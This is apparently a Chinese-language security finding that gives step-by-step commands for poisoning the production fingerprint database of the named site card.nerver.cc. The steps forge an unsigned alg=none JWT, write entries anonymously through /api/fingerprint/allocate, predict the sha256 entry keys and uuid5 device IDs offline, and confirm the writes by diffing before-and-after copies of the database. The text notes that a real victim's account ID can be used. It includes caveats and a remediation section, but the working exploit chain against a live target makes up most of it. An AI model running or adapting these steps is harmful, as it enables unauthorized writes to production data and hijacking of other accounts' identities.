# card.nerver.cc：生产指纹库可匿名写入 + 条目键可预测 → 指定账号指纹投毒

## 一句话结论
`POST /api/fingerprint/allocate` 不只是「零鉴权签发指纹」：每次调用都会把新条目**持久写入**站点根目录的 `fingerprint_profiles.json`。条目字典键恰为 `sha256(payload.chatgpt_account_id)`，完全可离线预测；`fingerprint_store._ensure_account_fingerprint` 又优先复用已存在条目。因此任何人无需任何凭据，就能为**任意已知 account_id 预占/固定**一条浏览器 + TLS 身份，后续该账号的真实作业会沿用这条被提前写入的 profile 与确定性 `device_id`（uuid5）。这是数据完整性/投毒问题，不是单纯信息泄露。

## 与既有条目的关系
- kb#27591（同产品、同端点）证明「零鉴权 + 只 decode 不 verify，alg=none 可换 fingerprint_id」。本条目在其上补**持久化与可预测键**的证据：生产库 436→437 条、新增键与本地 sha256 逐字符相同、响应 fingerprint_id 与落库条目一致、device_id 为 uuid5 可复算。
- kb#27599 的「无写入原语」仅指 SimpleHTTP 层 PUT/DELETE 返回 501（不能任意写文件），不否定本条的**业务层写库**。

## 前置条件
- 目标 `https://<target>` 公网可达；零账号、零 Cookie、零 Authorization。
- 能读到 `standalone_core/fingerprint_store.py` 与 `fingerprint_profiles.json`（该站 docroot 直出项目根目录，属同次评估的另一缺陷）。
- 本机 python3（离线拼 JWT、算 sha256/uuid5，不需要任何密钥）。
- `curl --noproxy '*'` 直连；走平台/本地代理常被改写或 TLS EOF，是本类目标最常见的假阴性来源。
- 验证纪律：只用一次性测试 account_id；不要覆盖已有真实条目；必须记录写入前后的条数与字节数。

## 步骤 0：源码确认根因（决定「可投毒」的关键三处）
```bash
curl -sS -k --noproxy '*' https://<target>/standalone_core/fingerprint_store.py -o fp_store.py
grep -nE "_account_key|_ensure_account_fingerprint|_save_store|STORE_PATH" fp_store.py
```
应看到等价实现：
- `_account_key(account_id) = hashlib.sha256(_text(account_id).encode("utf-8")).hexdigest()`
- `_ensure_account_fingerprint`：`accounts.get(key)` 命中则直接复用 `entry["profile"]`，不再重算
- `_save_store`：写 `parents[1]/fingerprint_profiles.json`

若键不是 sha256(account_id)，或命中后仍重算，则本条不成立（只是普通签发）。

## 步骤 1：取基线
```bash
curl -sS -k --noproxy '*' https://<target>/fingerprint_profiles.json -o before.json
python3 - <<'PY'
import json
d=json.load(open('before.json'))
print('accounts=', len(d['accounts']))
PY
```
记下条数 N（本案 436）与文件字节数（841,726B）。**基线必做**，否则无法证明增量来自本次写入。

## 步骤 2：离线预测键与 device_id
```bash
AID='<任意 UUID；可用目标账号的真实 chatgpt_account_id>'
python3 - "$AID" <<'PY'
import sys, hashlib, uuid
aid=sys.argv[1]
print('key =', hashlib.sha256(aid.encode()).hexdigest())
print('did =', uuid.uuid5(uuid.NAMESPACE_URL, 'direct-bind:'+aid))
PY
```
本案 `98bf6f6b-d6b4-4eec-acd8-7658322d4863` → key `44fea5ce...b606`、device_id `24033469-55a3-59da-a4df-90b6b60977c3`。uuid5 的命名空间与拼接前缀以源码为准，换构建需重读。

## 步骤 3：匿名写入（alg=none 空签名足够）
```bash
python3 - <<'PY' > tok.txt
import base64, json
def b64(o): return base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
print(b64({"alg":"none","typ":"JWT"})+"."+b64({"chatgpt_account_id":"<AID>","email":"probe@example.com","exp":4102444800})+".")
PY
TOK=$(cat tok.txt)
curl -sS -k --noproxy '*' -X POST https://<target>/api/fingerprint/allocate \
  -H 'Content-Type: application/json' \
  --data "{\"access_token\":\"$TOK\"}"
```
判据：HTTP 200 + `ok:true` + 回显的 `account_id` 等于自填值 + `fingerprint_id` 为 16 位小写 hex。

## 步骤 4：二次取库，证明真实落库且键可预测
```bash
curl -sS -k --noproxy '*' https://<target>/fingerprint_profiles.json -o after.json
python3 - <<'PY'
import json
b=json.load(open('before.json'))['accounts']; a=json.load(open('after.json'))['accounts']
new=set(a)-set(b)
print('delta=', len(a)-len(b), 'new=', new)
for k in new: print(k, a[k]['fingerprint_id'], a[k]['device_id'], list(a[k]))
PY
```
本案 delta=+1（436→437，841,726B→843,653B），新增键与步骤 2 预测值完全一致，`fingerprint_id` 与 allocate 响应一致。

## 判据速查
| 观测 | 结论 |
|---|---|
| 源码键=sha256(account_id) 且命中即复用 | 可预测、可预占 —— 投毒前提成立 |
| 写入后库条数 +1，新增键=本地 sha256 | 匿名持久写入成立 |
| allocate 响应 fingerprint_id = 落库条目 fingerprint_id | 写入归属确认 |
| 同一 AID 第二次调用返回同一条目/同一 fingerprint_id | 条目被复用（固定生效） |
| 库条数不变 / 接口 401 / 键对不上 | 本条不成立或实现不同，勿下结论 |

## 常见失败原因
1. **走了代理**：代理页/加壳/TLS EOF → 一律 `--noproxy '*'`；`requests` 用 `trust_env=False`。
2. **只打 allocate 不看库**：只能证明「签发」，不能证明「写入/投毒」；必须取前后两份 JSON 对比。
3. **JWT 拼错**：必须三段、末尾保留空签名段；urlsafe 且去掉 padding。
4. **覆盖真实条目**：会污染生产数据且不可回滚；先用一次性 AID 验证，真实 AID 仅做「是否已存在」的只读判断。
5. **把 profile 内容当成完全自选**：本案写入的 profile 由服务端 `random_profile()` 生成，未验证请求体能否显式指定 profile 字段；可确证的是「何时、为哪个 account_id 首次生成」由攻击者决定，从而固定该账号后续复用的身份。

## 影响与边界
- 影响：生产指纹库可被匿名写脏；对任意已知 `chatgpt_account_id` 可抢先占位，使其后续绑卡/提链作业沿用预先写入的 profile 与确定性 device_id，属于可投毒的完整性缺陷（medium）。
- 未取得：任何账号密码、Cookie、后台权限、数据库访问。不要按 critical 汇报。
- 修复方向（供报告）：写入接口加鉴权与归属校验；条目键改为不可预测的服务端随机 ID + 账号绑定校验；对已存在条目做来源校验而非无条件复用。